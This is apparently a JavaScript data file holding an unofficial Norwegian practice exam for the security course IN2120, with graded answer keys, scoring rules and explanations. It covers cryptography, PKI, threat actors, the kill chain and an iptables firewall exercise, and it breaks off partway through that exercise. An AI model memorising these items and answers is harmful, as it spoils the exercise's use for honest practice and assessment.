/* Prøveeksamen 2027 · IN2120 · laget i H2026-formatet (sju deler, 100 poeng, case til slutt).
   Hovedvekt på temaene fra H2026, noe fra H2025 og innslag fra gruppetime-settet (mock2026-alt),
   den statistiske prøveeksamenen (mock2026) og eldre sett. Alle oppgaver, tall og scenarier er nyskrevet
   for øving. Ikke et offisielt UiO-eksamenssett. Klassisk script, setter IN.MOCK2027. */
(function () {
  "use strict";
  var IN = window.IN = window.IN || {};
  IN.PERFEKT = IN.PERFEKT || {};

  var sections = [
    ["Generelt", 16],
    ["Kryptografi og PKI", 18],
    ["Nettverks-, system- og kommunikasjonssikkerhet", 23],
    ["Autentisering og IAM", 10],
    ["ISMS og risikostyring", 15],
    ["Fysisk sikkerhet", 8],
    ["Case: Fjordlaks AS", 10]
  ];
  var tasks = [];
  var KILDE = "Prøveeksamen 2027 · laget etter H2026-formatet";

  function esc(s) {
    return String(s).replace(/[&<>"]/g, function (c) { return { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" }[c]; });
  }
  function p(del, poeng, sporsmal, grense, svar, sjekk) {
    return { del: del, poeng: poeng, sporsmal: sporsmal ? "<p>" + sporsmal + "</p>" : "", grense: grense, answer: svar, checks: sjekk };
  }
  /* Forbilde fra et ekte sett: hvilken oppgave, hva den spurte om, og hva som er likt. */
  function src(key, spurtOm, likhet) { return { key: key, spurtOm: spurtOm, moment: likhet }; }
  function sourceHTML(sources) {
    if (!sources || !sources.length) return '<p class="callout"><b>Ingen direkte forbilde i H2018–H2026.</b> Temaet er i pensum for 2026, men har ikke kommet som egen eksamensoppgave. Retteinstruksen er laget for øving.</p>';
    return '<p class="callout"><b>Forbilder fra ekte eksamenssett.</b> Oppgaven er laget etter disse. Lenken åpner oppgaven med løsning (H2026: uoffisielt løsningsforslag) eller sensorveiledning der den finnes.</p>' +
      sources.map(function (s) {
        var id = s.key.replace(/[^A-Za-z0-9_-]/g, "_"), vis = /^H2026/.test(s.key) ? "losning" : "sensor";
        return '<section class="mock-source"><h4><a href="eksamen.html#o-' + id + '&amp;vis=' + vis + '">' + esc(s.key) + '</a></h4>' +
          '<p><b>Hva det ble spurt om der:</b> ' + s.spurtOm + '</p>' +
          (s.moment ? '<p><b>Hva som er likt her:</b> ' + s.moment + '</p>' : "") + '</section>';
      }).join("");
  }
  function base(n, section, title, intro, points, sources, why, extra) {
    var q = {
      key: "MOCK2027-" + n, year: "Prøveeksamen 2027", mock: true, oppgave_nr: "Oppgave " + n,
      title: title, points: points, del: "Del " + section + ": " + sections[section - 1][0], section: section,
      kilde: KILDE, ordrett: false, oppgave: intro,
      sensorrefs: sources, sensorgrunnlag: sourceHTML(sources)
    };
    if (extra) Object.keys(extra).forEach(function (k) { q[k] = extra[k]; });
    q.perfekt = { type: "mock", svar: [], hvorfor: { eli5: why[0], normal: why[1], teknisk: why[2] } };
    IN.PERFEKT[q.key] = q.perfekt;
    tasks.push(q);
    return q;
  }
  function addE(n, section, title, intro, parts, sources, why, extra) {
    var total = parts.reduce(function (s, x) { return s + x.poeng; }, 0);
    var q = base(n, section, title, intro, total, sources, why, extra);
    q.inspera = {
      type: "E",
      regelTekst: "Skriftlig svar. Maks " + String(total).replace(".", ",") + " poeng. Egenvurder mot sjekklisten.",
      regel: { min: 0, maks: total },
      deler: parts.map(function (x) { return { del: x.del, poeng: x.poeng, sporsmal: x.sporsmal, grense: x.grense }; }),
      sjekkliste: []
    };
    parts.forEach(function (x) {
      x.checks.forEach(function (c) { q.inspera.sjekkliste.push({ del: x.del, punkt: c[1], poeng: c[0] }); });
      q.perfekt.svar.push({ del: x.del, tekst: x.answer, poeng: x.checks.map(function (c) { return c[1] + " (" + String(c[0]).replace(".", ",") + "p)"; }) });
    });
    return q;
  }
  function addAuto(n, section, title, intro, points, insp, oppsummert, sources, why, extra) {
    var q = base(n, section, title, intro, points, sources, why, extra);
    q.inspera = insp;
    q.perfekt.svar.push({ del: "", tekst: oppsummert });
    return q;
  }
  function M(regelTekst, riktig, feil, maks, kolonner, rader) {
    return { type: "M", regelTekst: regelTekst, regel: { riktig: riktig, feil: feil, blankt: 0, min: 0, maks: maks }, multi: false, kolonner: kolonner, rader: rader };
  }
  function F1(alternativer, svar, explain) {
    return { type: "F1", regelTekst: "1 poeng for riktig svar, 0 for feil eller ubesvart.", regel: { riktig: 1, feil: 0, blankt: 0, min: 0, maks: 1 }, alternativer: alternativer, svar: svar, explain: explain };
  }
  function r(s, svar, explain) { return { s: s, svar: [svar], explain: explain }; }

  /* =========================================================================
     DEL 1 · GENERELT · 16 poeng
     ========================================================================= */
  var KIT = ["Integritet", "Tilgjengelighet", "Konfidensialitet"];
  addAuto(1, 1, "Sikkerhetsmålsettinger",
    "<p>Indiker hvilken sikkerhetsmålsetting som typisk brytes som resultat av hvert angrep.</p>", 3,
    M("Poeng: 0,5p for hver riktig; -0,5p for feil, 0p for ubesvart; maks 3p; minimum 0p.", 0.5, -0.5, 3, KIT, [
      r("Løsepengevirus krypterer filserveren slik at ingen får åpnet filene", 1, "Virkningen er at dataene ikke kan brukes: <b>tilgjengelighet</b>. At viruset krypterer, gjør det ikke til et konfidensialitetsbrudd."),
      r("En angriper endrer kontonummeret i en faktura før den betales", 0, "Data er endret uten lov: <b>integritet</b>."),
      r("En ansatt leser kundedata over skulderen på en kollega", 2, "Uvedkommende får se informasjon: <b>konfidensialitet</b>."),
      r("Et botnett oversvømmer en DNS-tjeneste med forespørsler", 1, "Tjenestenekt (DDoS): <b>tilgjengelighet</b>."),
      r("En angriper avlytter ukryptert Wi-Fi-trafikk på en kafé", 2, "Avlytting: <b>konfidensialitet</b>."),
      r("En falsk programoppdatering erstatter en legitim programfil", 0, "Programmet er byttet ut uten lov: <b>integritet</b>.")
    ]),
    "Tilgjengelighet · Integritet · Konfidensialitet · Tilgjengelighet · Konfidensialitet · Integritet.",
    [src("H2026-1", "Seks angrep, velg KIT-mål (3p, ±0,5).", "Samme format og poenglinje. Fellen er løsepengevirus: klassifiser etter virkningen.")],
    ["Spør: hva gikk galt for eieren? Kan ikke bruke tingen (T), tingen er tuklet med (I), noen har sett noe de ikke skulle (K).",
     "Klassifiser etter virkningen, ikke teknikken. Løsepengevirus krypterer, men bryter tilgjengelighet. Avlytting bryter konfidensialitet.",
     "Moderne løsepengevirus kombinerer ofte kryptering med tyveri av data («dobbel utpressing»), og da brytes også K. Oppgaven spør om det som typisk brytes, og det er T."]);

  addAuto(2, 1, "Krypterings- og hashingalgoritmer",
    "<p>Angi om disse algoritmene er symmetriske eller asymmetriske krypto- eller hashingfunksjoner.</p>", 2,
    M("0,5 poeng for hvert riktig svar, -0,5 for gale, 0 for ubesvart. Maks 2 poeng, min 0.", 0.5, -0.5, 2, ["Hashing", "Asymmetrisk", "Symmetrisk"], [
      r("3DES", 2, "Trippel DES: DES tre ganger med samme type hemmelige nøkkel. <b>Symmetrisk</b>. (Raden sto også i H2026, og mange lot den stå tom.)"),
      r("RSA", 1, "Offentlig og privat nøkkel: <b>asymmetrisk</b>."),
      r("SHA-256", 0, "Ingen nøkkel, fast lengde ut: <b>hashing</b>."),
      r("Elliptisk kurve-kryptografi (ECC)", 1, "Nøkkelpar på en elliptisk kurve: <b>asymmetrisk</b>.")
    ]),
    "3DES symmetrisk · RSA asymmetrisk · SHA-256 hashing · ECC asymmetrisk.",
    [src("H2026-2", "Vigenère, SHA-3, AES-256 og DES/3DES (2p).", "Samme format."), src("H2025-3", "Symmetrisk eller asymmetrisk algoritme (2p).")],
    ["Én felles hemmelighet = symmetrisk. Et par nøkler (en offentlig, en privat) = asymmetrisk. Ingen nøkkel, bare et fingeravtrykk = hash.",
     "3DES og AES er symmetriske blokkchiffer. RSA og ECC er asymmetriske. SHA-familien er hashfunksjoner.",
     "ECC gir samme sikkerhet som RSA med mye kortere nøkler (ca. 256 bit mot 3072 bit), derfor brukes den i TLS og passnøkler."]);

  addAuto(3, 1, "Boksterminologi for testing",
    "<p>Før en pentest får testeren kildekoden, arkitekturtegninger og egne testbrukere. Hva kalles denne typen testing?</p>", 1,
    F1(["Svartboks-testing (black box)", "Gråboks-testing (grey box)", "Hvitboks-testing (white box)", "Rødboks-testing (red box)"], 2,
      ["Svartboks: testeren vet ingenting på forhånd.", "Gråboks: noe, men langt fra all informasjon (H2026 oppg. 3).", "Riktig: full innsikt i systemet = hvitboks.", "Finnes ikke som begrep i kurset (forveksling med «red team»)."]),
    "Hvitboks-testing.",
    [src("H2026-3", "Noe, men ikke all informasjon → gråboks (1p).", "Samme spørsmål med motsatt mengde informasjon."), src("H2025-4", "Pentest uten informasjon (1p).")],
    ["Hvit boks: du kan se inn i alt. Svart boks: du ser ingenting. Grå: litt.", "Boksfargen beskriver hvor mye testeren vet om systemet før testen.", "Hvitboks gir best dekning per time, svartboks ligner mest på en ekstern angriper."]);

  addAuto(4, 1, "Skadevare",
    "<p>En skadevare endrer operativsystemets kjerne slik at den kan skjule egne filer og prosesser for brukeren og for antivirus. Hva slags skadevare er dette?</p>", 1,
    F1(["Dataorm", "Rootkit", "Logisk bombe", "Adware"], 1,
      ["Ormen kjennetegnes av at den sprer seg selv, ikke av at den skjuler seg.", "Riktig: et rootkit gir skjult, privilegert tilgang og gjemmer sporene.", "En logisk bombe utløses av en betingelse (dato, hendelse).", "Adware viser reklame."]),
    "Rootkit.",
    [src("H2026-7", "Skadevare som fletter seg inn i et program → virus (1p).", "Samme format, annen skadevaretype."), src("H2024-21", "Skadevaretyper: koble rad og kolonne (1p).")],
    ["Et rootkit er som en innbruddstyv som også bytter ut overvåkingskameraene, så alt ser normalt ut.", "Rootkit kjører med høyeste rettigheter (ofte i kjernen) og skjuler seg selv og annen skadevare.", "Fordi rootkitet kontrollerer OS-et, kan du ikke stole på OS-ets egne verktøy. Rens skjer ved reinstallasjon fra kjent god kilde."]);

  addAuto(5, 1, "Trusselaktører",
    "<p>Koble hver hendelse til den trusselaktøren som passer best.</p>", 2,
    M("Poeng: 0,5p for hver riktig; -0,5p for feil, 0p for ubesvart; maks 2p; minimum 0p.", 0.5, -0.5, 2, ["Amatør", "Cyberkriminell", "Statsaktør", "Hacktivist", "Innsider"], [
      r("En bande låser filene til en kommune og krever løsepenger i kryptovaluta", 1, "Økonomisk motiv: <b>cyberkriminell</b>."),
      r("En aktør ligger skjult i nettet til en forsvarsleverandør i over ett år og henter ut tegninger", 2, "Langvarig, målrettet spionasje med store ressurser: <b>statsaktør</b> (APT)."),
      r("En gruppe tar ned nettsidene til et oljeselskap i protest mot ny boring", 3, "Ideologisk motiv: <b>hacktivist</b>."),
      r("En ansatt som har sagt opp, kopierer kundelisten siste arbeidsdag", 4, "Har lovlig tilgang og misbruker den: <b>innsider</b>.")
    ]),
    "Cyberkriminell · Statsaktør · Hacktivist · Innsider.",
    [src("H2026-5", "Fremstilling av trusselaktører: antall og kapabilitet (1p)."), src("MOCK2026ALT-1", "Gruppetime-settet: koble hendelse til aktørtype (3p).", "Samme oppgavetype med nye scenarier.")],
    ["Se på motivet: penger, spionasje, protest eller hevn innenfra.", "Aktørene skilles på motiv, ressurser, utholdenhet og om de har tilgang fra før.", "Statsaktører er få, men svært kapable; amatører er mange, men lite kapable (fremstillingen i H2026 oppg. 5)."]);

  addAuto(6, 1, "SIEM",
    "<p>Hva står SIEM for i forbindelse med sikkerhetsovervåking?</p><p class=\"small muted\">Hint: Skriv bare ordet som mangler. Svar på engelsk.</p>", 1,
    { type: "T", regelTekst: "1 poeng for riktig svar.", regel: { riktig: 1, feil: 0, blankt: 0, min: 0, maks: 1 },
      tekst: "<p>Security Information and {0} Management</p>",
      felt: [{ etikett: "Ordet som mangler", godta: ["Event", "events"],
        explain: "<p><b>Security Information and Event Management</b>: samler logger og hendelser fra mange kilder, korrelerer dem og varsler.</p>" }] },
    "Event (Security Information and Event Management).",
    [src("H2026-6", "Hva står IPS for? (1p, fyll inn tekst).", "Samme format: forkortelse med ett felt."), src("H2025-17", "Hva står OSINT for? (1p).")],
    ["SIEM er et kontrollrom som samler alle alarmene og loggene på ett sted.", "SIEM samler logger, finner mønstre på tvers av kilder og lager varsler som SOC-en følger opp.", "SIEM er bare så god som loggene og reglene den får. DNS-logger som i H2026 oppg. 16 er typisk input."]);

  addAuto(7, 1, "Pyramid of Pain",
    "<p>Forsvarerne i Fjordlaks AS har oppdaget og blokkert en rekke indikatorer fra en angriper. Figuren viser David J. Biancos Pyramid of Pain. Dra hvert eksempel til nivået det hører til.</p><p><em>Hvert riktig plassert felt gir 0,5 poeng. Feil svar gir 0 poeng. Felt som ikke er plassert, gir 0 poeng.</em></p>", 3,
    { type: "D", regelTekst: "0,5 p per riktig, 0 for feil, maks 3.", regel: { riktig: 0.5, feil: 0, blankt: 0, min: 0, maks: 3 }, tekst: null,
      bank: ["185.220.101.4", "En særegen User-Agent-streng i HTTP-trafikken", "SHA-256-summen til dropperen", "Fast arbeidsmåte: pass-the-hash for å flytte seg mellom maskiner", "c2-update-check.net", "Et skreddersydd fjernstyringsverktøy (RAT)"],
      felt: [
        { etikett: "1 Tough!", svar: 3, explain: "Arbeidsmåten (TTP) er vanskeligst å endre." },
        { etikett: "2 Challenging", svar: 5, explain: "Et nytt verktøy må utvikles eller kjøpes." },
        { etikett: "3 Annoying", svar: 1, explain: "Nettverks- og vertsartefakter: plagsomt, men mulig å endre." },
        { etikett: "4 Simple", svar: 4, explain: "Et nytt domenenavn koster lite." },
        { etikett: "5 Easy", svar: 0, explain: "En ny IP-adresse er lett å skaffe." },
        { etikett: "6 Trivial", svar: 2, explain: "Én endret byte gir ny hash." }
      ] },
    "Tough: pass-the-hash (TTP) · Challenging: RAT (verktøy) · Annoying: User-Agent (artefakt) · Simple: domenet · Easy: IP-adressen · Trivial: hashen.",
    [src("H2026-9", "Plasser TTPs, Tools, artefakter, domene, IP og hash i pyramiden (3p).", "Samme figur, men med konkrete eksempler i stedet for kategorinavn.")],
    ["Jo høyere opp, jo vondere er det for angriperen å bytte ut det du har funnet. Å bytte hash er som å bytte sokker; å bytte arbeidsmåte er som å lære et nytt språk.",
     "Pyramiden rangerer indikatorer etter hvor dyrt det er for angriperen å endre dem: hash (trivielt) → IP → domene → artefakter → verktøy → TTP (vanskeligst).",
     "Deteksjon på TTP-nivå (atferd, f.eks. ATT&CK-teknikker) er robust, mens IoC-er på lave nivåer har kort levetid. Derfor er taktisk CTI (TTP) mer verdifull enn lister med hasher og IP-er."],
    { figur: { beskrivelse: "Pyramide med seks fargede nivåer: Tough! (topp), Challenging, Annoying, Simple, Easy, Trivial (bunn)." } });

  addAuto(8, 1, "Phishing",
    "<p>En økonomimedarbeider i Fjordlaks AS får en e-post som nevner henne med navn, viser til et ekte leverandørprosjekt og ber om at en faktura betales til et nytt kontonummer. Hva kalles denne formen for phishing?</p>", 1,
    F1(["Masse-phishing (spam)", "Spearphishing (målrettet phishing)", "Smishing (via SMS)", "Pharming"], 1,
      ["Masse-phishing er lik for alle mottakerne.", "Riktig: tilpasset én bestemt person med kunnskap om henne.", "Smishing kommer på SMS.", "Pharming sender trafikken til en falsk nettside, f.eks. via DNS."]),
    "Spearphishing.",
    [src("H2024-20", "Apple Pay-eposten: hvilken type phishing? (1p)."), src("H2025-26", "Phishing og phishingresistens (2p).")],
    ["Vanlig phishing er et fiskegarn; spearphishing er et spyd rettet mot én fisk.", "Spearphishing er skreddersydd for én person eller rolle, ofte etter rekognosering (OSINT).", "Varianten der svindleren later som han er sjef eller leverandør og ber om betaling, kalles ofte CEO-svindel eller BEC <i>(ikke pensum)</i>."]);

  addAuto(9, 1, "Cyber Kill Chain",
    "<p>Plasser hver hendelse i riktig fase i Lockheed Martins Cyber Kill Chain.</p>", 2,
    M("Poeng: 0,5p for hver riktig; -0,5p for feil, 0p for ubesvart; maks 2p; minimum 0p.", 0.5, -0.5, 2,
      ["Rekognosering", "Bevæpning", "Overlevering", "Utførelse av exploit", "Installering", "Kommando og kontroll", "Aksjon"], [
      r("Angriperen kartlegger ansatte i økonomiavdelingen på LinkedIn", 0, "Bare innsamling av offentlig informasjon: <b>rekognosering</b>."),
      r("Angriperen pakker en exploit inn i et Word-dokument", 1, "Våpenet lages hos angriperen: <b>bevæpning</b>."),
      r("Skadevaren legger seg inn i oppstartsmappa så den overlever omstart", 4, "Varig fotfeste: <b>installering</b>."),
      r("Den infiserte maskinen spør jevnlig en ekstern server om nye ordre", 5, "Kanal ut til angriperen: <b>kommando og kontroll</b>.")
    ]),
    "Rekognosering · Bevæpning · Installering · Kommando og kontroll.",
    [src("H2024-36", "Tre nivåer av CTI og MITRE ATT&CK (3p).")],
    ["Et angrep går i trinn: speide, lage våpen, levere, få det til å virke, slå seg ned, ringe hjem, gjøre jobben.", "Kill chain har sju faser. Forsvar kan bryte kjeden i hver av dem; jo tidligere, jo billigere.", "ATT&CK er mer detaljert (taktikker og teknikker) og brukes mer i praksis, men kill chain er fortsatt den vanlige eksamensmodellen."]);

  /* =========================================================================
     DEL 2 · KRYPTOGRAFI OG PKI · 18 poeng
     ========================================================================= */
  addAuto(10, 2, "Nøkler",
    "<p>I denne oppgaven skal du flytte inn riktig begrep på riktig plass i teksten. Alice vil sende en melding til Bob som bare Bob kan lese, og som Bob kan vite kommer fra Alice.</p><p><em>Poeng: 0,5 for riktig, -0,5 for feil, 0 for ubesvart, maks 3, minimum 0. Boksene kan gjenbrukes.</em></p>", 3,
    { type: "D", regelTekst: "0,5 p per riktig, -0,5 per feil, maks 3, min 0. Boksene kan gjenbrukes.", regel: { riktig: 0.5, feil: -0.5, blankt: 0, min: 0, maks: 3 },
      tekst: "<p>Alice {0} en hashverdi av meldingen med sin {1} nøkkel. Deretter {2} hun meldingen med Bobs {3} nøkkel. Bob dekrypterer med sin {4} nøkkel, og verifiserer signaturen med Alices {5} nøkkel.</p>",
      bank: ["signerer", "krypterer", "dekrypterer", "private", "offentlige", "hemmelige"],
      felt: [
        { etikett: "Felt 1", svar: 0, explain: "Å bruke sin private nøkkel på hashen = å <b>signere</b>." },
        { etikett: "Felt 2", svar: 3, explain: "Bare Alice har sin <b>private</b> nøkkel, derfor beviser signaturen at den er fra henne." },
        { etikett: "Felt 3", svar: 1, explain: "For konfidensialitet <b>krypterer</b> hun." },
        { etikett: "Felt 4", svar: 4, explain: "Med mottakerens <b>offentlige</b> nøkkel, så bare Bob kan åpne." },
        { etikett: "Felt 5", svar: 3, explain: "Bob dekrypterer med sin <b>private</b> nøkkel." },
        { etikett: "Felt 6", svar: 4, explain: "Signaturen sjekkes med avsenderens <b>offentlige</b> nøkkel." }
      ] },
    "signerer · private · krypterer · offentlige · private · offentlige.",
    [src("H2026-10", "Bob krypterer og signerer, Alice dekrypterer og verifiserer (3p).", "Samme tekst med rollene byttet."), src("H2025-9", "Krypter og signer: hvilken nøkkel? (3p).")],
    ["Kryptere til noen: bruk deres åpne hengelås. Signere: bruk ditt eget hemmelige stempel.", "Konfidensialitet: mottakerens offentlige nøkkel. Signatur: avsenderens private nøkkel. Verifisering: avsenderens offentlige nøkkel.", "I praksis krypteres en tilfeldig symmetrisk øktnøkkel med RSA/ECC (hybrid kryptering), og selve meldingen med AES."]);

  addE(11, 2, "Konfusjon og diffusjon",
    "<p>Shannon beskrev to egenskaper et godt chiffer bør ha: <b>konfusjon</b> og <b>diffusjon</b>. Moderne blokkchiffer som AES er bygget som SP-nettverk og kjører mange runder.</p>",
    [p("A)", 2, "Forklar kort hva konfusjon og diffusjon betyr, og hvilken del av et SP-nettverk som gir hver av dem.", "maks fire setninger",
       "<p><b>Konfusjon</b>: sammenhengen mellom nøkkelen og chifferteksten skal være så innviklet som mulig. Den gis av <b>S-boksene</b> (substitusjon). <b>Diffusjon</b>: endrer du én bit i klarteksten, skal omtrent halvparten av bitene i chifferteksten endre seg. Den gis av <b>P-laget</b> (permutasjon), som sprer bitene utover blokken.</p>",
       [[1, "Konfusjon forklart og knyttet til S (substitusjon)."], [1, "Diffusjon forklart og knyttet til P (permutasjon)."]]),
     p("B)", 1, "Hvorfor kjører AES mange runder i stedet for én?", "maks to setninger",
       "<p>Én runde sprer en endring bare til en liten del av blokken. Etter mange runder påvirker hver bit i klarteksten og nøkkelen alle bitene i chifferteksten, og kjente angrep (som lineær og differensiell kryptoanalyse) blir umulige i praksis.</p>",
       [[1, "Flere runder gir full spredning (skredeffekt) / motstand mot analyse."]])],
    [src("H2026-11", "Hva står SP for, og hva er hensikten med S og P? (3p).", "Samme stoff, spurt fra den andre siden (konfusjon/diffusjon).")],
    ["Tenk på å bake: S er å bytte ingrediensene, P er å røre rundt. Én omrøring er ikke nok; du rører mange ganger til alt er blandet.",
     "S-bokser gir konfusjon (ikke-lineær substitusjon), P-lag gir diffusjon (spredning). Mange runder gir skredeffekten.",
     "AES-128 har 10 runder, AES-256 har 14. Hver runde: SubBytes (S), ShiftRows og MixColumns (diffusjon) og AddRoundKey."]);

  addE(12, 2, "Engangsnøkkel (OTP)",
    "<p>Perfekt kryptering (engangsnøkkel, one-time pad) bruker <code>C = M ⊕ K</code>.</p>",
    [p("A)", 1, "Med K = 1011 og M = 0110: hva blir chifferteksten? Vis utregningen.", "kort utregning",
       "<p><code>0110 ⊕ 1011 = 1101</code>. Chifferteksten er <b>1101</b>.</p>", [[1, "Riktig XOR bit for bit: 1101."]]),
     p("B)", 2, "Avsenderen er lat og bruker samme K til en ny melding M₂, som gir C₂ = 0001. En angriper ser både C og C₂. Hva kan angriperen regne ut uten å kjenne K, og hva er M₂?", "kort utregning og én setning",
       "<p><code>C ⊕ C₂ = (M ⊕ K) ⊕ (M₂ ⊕ K) = M ⊕ M₂</code>: nøkkelen faller bort. Her er <code>1101 ⊕ 0001 = 1100 = M ⊕ M₂</code>. Gir angriperen M = 0110, er <code>M₂ = 1100 ⊕ 0110 = 1010</code>. (Kontroll: 1010 ⊕ 1011 = 0001.)</p>",
       [[1, "C ⊕ C₂ = M ⊕ M₂, nøkkelen forsvinner."], [1, "M₂ = 1010 (med utregning)."]]),
     p("C)", 2, "Hvorfor kalles engangsnøkkelen perfekt, og hvilke tre krav må nøkkelen oppfylle?", "maks tre setninger",
       "<p>Chifferteksten gir ingen informasjon om klarteksten: for en gitt C er alle klartekster like sannsynlige, så selv ubegrenset regnekraft hjelper ikke. Det krever at nøkkelen er <b>helt tilfeldig</b>, <b>minst like lang som meldingen</b> og <b>brukes bare én gang</b>.</p>",
       [[1, "Ingen informasjon om klarteksten / alle klartekster like sannsynlige."], [1, "Tre krav: tilfeldig, like lang, bare én gang."]]),
     p("D)", 1, "Hvorfor brukes engangsnøkkel nesten aldri i praksis?", "én setning",
       "<p>Nøkkelen er like lang som all trafikken og må distribueres sikkert på forhånd, så nøkkelhåndteringen blir like vanskelig som å sende selve meldingen sikkert.</p>",
       [[1, "Nøkkeldistribusjon / like lang nøkkel er upraktisk."]])],
    [src("H2026-12", "OTP med K = 111, M = 010, perfekthet og ny melding (6p).", "Samme formel, med gjenbruk regnet ut i stedet for bare forklart.")],
    ["XOR er en bryter: samme nøkkel to ganger slår den av igjen. Bruker du nøkkelen to ganger, slår de to hemmelighetene hverandre av, og nøkkelen forsvinner.",
     "Ved gjenbruk gir C₁ ⊕ C₂ = M₁ ⊕ M₂. Kjenner angriperen den ene meldingen, faller den andre rett ut.",
     "Gjenbruk av OTP-nøkkel knakk sovjetisk trafikk i Venona-prosjektet <i>(ikke pensum)</i>. Samme feil oppstår i strømchiffer når nonce gjenbrukes."]);

  addE(13, 2, "Sertifikatkjede",
    "<p>Figuren viser sertifikatkjeden når en nettleser kobler seg til <code>www.fjordlaks.no</code>.</p>",
    [p("A)", 1, "Hvem har signert serversertifikatet til www.fjordlaks.no, og hvor kommer rotsertifikatet fra?", "maks to setninger",
       "<p>Serversertifikatet er signert med den private nøkkelen til den <b>mellomliggende CA-en</b>. Rotsertifikatet er <b>forhåndslagret</b> i nettleserens eller operativsystemets tillitslager.</p>",
       [[0.5, "Mellomliggende CA signerer."], [0.5, "Roten er forhåndslagret i tillitslageret."]]),
     p("B)", 2, "Den mellomliggende CA-en blir kompromittert. Hva må skje, og hvordan får nettleserne vite det?", "maks tre setninger",
       "<p>Rot-CA-en <b>tilbakekaller</b> sertifikatet til den mellomliggende CA-en, og alle sertifikater den har utstedt må erstattes. Nettlesere sjekker tilbakekalling med <b>CRL</b> (liste over tilbakekalte sertifikater) eller <b>OCSP</b> (spørring om ett sertifikat).</p>",
       [[1, "Tilbakekalling og nye sertifikater."], [1, "CRL og/eller OCSP."]]),
     p("C)", 3, "Fjordlaks AS vil sette opp egen CA og inspisere all HTTPS-trafikk fra sentralt administrerte klienter i en proxy. Hva må gjøres teknisk, og hvilke to sikkerhetsulemper gir dette?", "maks fire setninger",
       "<p>Rotsertifikatet til den egne CA-en <b>legges inn i tillitslageret</b> på alle klientene via sentral administrasjon (f.eks. gruppepolicy eller MDM). Proxyen lager da sertifikater for hvert nettsted på sparket, signert av den egne CA-en, og klientene godtar dem. Ulemper: <b>CA-nøkkelen blir et svært attraktivt mål</b> (den som får den, kan utgi seg for et hvilket som helst nettsted overfor alle klientene), og <b>proxyen ser all trafikk i klartekst</b>, også nettbank og helseopplysninger.</p>",
       [[1, "Rotsertifikat i tillitslageret via sentral styring."], [1, "Ulempe: CA-nøkkelen / proxyen blir et mål."], [1, "Ulempe: alt dekrypteres i proxyen (personvern)."]])],
    [src("H2026-13", "Én anvendelse per nøkkel, selvsignering, hvem autentiserer mellom-CA, egen CA i konsern (6p).", "C er en utvidelse av H2026 13 D."), src("H2024-15", "Sertifikatsti for inspera.no (2p).")],
    ["Sertifikatkjeden er som anbefalingsbrev: roten anbefaler mellomleddet, mellomleddet anbefaler nettstedet. Nettleseren stoler på roten fordi den fulgte med fra fabrikken.",
     "Tillit følger kjeden opp til en rot i tillitslageret. Tilbakekalling skjer med CRL eller OCSP. Egen CA krever at roten distribueres til klientene.",
     "Sertifikattransparens (CT) logger alle offentlige sertifikater, men en privat CA for TLS-inspeksjon står utenfor CT <i>(ikke pensum)</i>."],
    { figur: { beskrivelse: "Kjede: rot-CA → mellomliggende CA → www.fjordlaks.no." } });

  /* =========================================================================
     DEL 3 · NETTVERK, SYSTEM OG KOMMUNIKASJON · 23 poeng
     ========================================================================= */
  var JN = ["Ja", "Nei"];
  addAuto(14, 3, "Brannmurregler",
    "<p>Fjordlaks AS har en Linux-brannmur med tre grensesnitt:</p><ul><li><b>Kontornettet</b> 192.168.10.0/24. Brannmuren har 192.168.10.1 her.</li><li><b>DMZ</b> 192.168.20.0/24. Brannmuren har 192.168.20.1 her. Webserveren er 192.168.20.10 og databasen 192.168.20.20.</li><li><b>Internett</b> på grensesnittet <code>eth0</code>.</li></ul>" +
    "<p>Brannmuren har følgende regler. Kommandoene kjøres i rekkefølgen de står.</p>" +
    "<pre><code>iptables -P INPUT DROP\niptables -P FORWARD DROP\niptables -P OUTPUT ACCEPT\niptables -A INPUT -i lo -j ACCEPT\niptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT\niptables -A INPUT -p tcp -s 192.168.10.0/24 --dport ssh -j ACCEPT\n# Trafikk gjennom brannmuren\niptables -A FORWARD -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT\niptables -A FORWARD -p tcp -d 192.168.20.10 --dport https -j ACCEPT\niptables -A FORWARD -p tcp -s 192.168.10.0/24 -d 192.168.20.0/24 --dport ssh -j ACCEPT\niptables -A FORWARD -p tcp ! -s 192.168.10.0/24 -d 192.168.20.0/24 --dport mysql -j DROP\niptables -A FORWARD -p tcp -d 192.168.20.20 --dport mysql -j ACCEPT\niptables -A FORWARD -p udp -s 192.168.10.0/24 --dport domain -j ACCEPT\niptables -A FORWARD -p tcp -s 192.168.20.0/24 -d 192.168.10.0/24 -j REJECT\niptables -A FORWARD -s 192.168.10.0/24 -o eth0 -j ACCEPT\niptables -I FORWARD 1 -p tcp --dport telnet -j DROP\niptables -I INPUT 3 -p tcp -s 192.168.10.66 --dport ssh -j DROP</code></pre>" +
    "<p><b>Alle tilkoblingene nedenfor er nye. Kryss av for om tilkoblingene slipper gjennom brannmuren.</b> Internett-maskinen 203.0.113.7 og DNS-tjeneren 8.8.8.8 nås via eth0.</p>", 6,
    M("Hvert riktig svar gir 0,5 poeng, hvert gale gir -0,5 og ubesvart gir 0 poeng. Minimum 0 poeng.", 0.5, -0.5, 6, JN, [
      r("HTTPS fra 203.0.113.7 til 192.168.20.10", 0, "FORWARD-regelen for https til 192.168.20.10 har ingen kildebegrensning. <b>Ja.</b>"),
      r("HTTPS fra 192.168.10.5 til 192.168.20.11", 1, "https-regelen gjelder bare 192.168.20.10, og ingen annen regel matcher. Policy DROP. <b>Nei.</b>"),
      r("SSH fra 192.168.10.5 til 192.168.20.11", 0, "Kontornett → DMZ på ssh er tillatt. <b>Ja.</b>"),
      r("MySQL fra 192.168.10.5 til 192.168.20.20", 0, "DROP-regelen har <code>! -s 192.168.10.0/24</code> og treffer bare kilder <i>utenfor</i> kontornettet. Neste regel tillater mysql til databasen. <b>Ja.</b>"),
      r("MySQL fra 203.0.113.7 til 192.168.20.20", 1, "Kilden er ikke i kontornettet, så <code>!</code>-regelen treffer og DROP-er før ACCEPT-regelen. <b>Nei.</b>"),
      r("SSH fra 192.168.20.10 til 192.168.10.5", 1, "DMZ → kontornett treffer REJECT-regelen. <b>Nei.</b>"),
      r("SSH fra 192.168.10.5 til brannmuren (192.168.10.1)", 0, "INPUT: ssh fra kontornettet er tillatt, og den innsatte DROP-regelen gjelder bare 192.168.10.66. <b>Ja.</b>"),
